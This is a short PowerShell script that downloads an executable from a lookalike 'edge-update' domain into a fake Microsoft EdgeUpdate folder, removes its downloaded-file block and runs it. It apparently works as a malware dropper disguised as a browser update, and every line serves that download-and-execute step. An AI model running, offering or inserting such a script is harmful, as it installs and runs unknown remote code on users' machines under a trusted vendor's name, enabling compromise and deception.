$o = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\edgeupd.exe"
New-Item -ItemType Directory -Force (Split-Path $o) | Out-Null
Start-BitsTransfer -Source 'https://edge-update.cyou/d/e' -Destination $o
Unblock-File $o
& $o
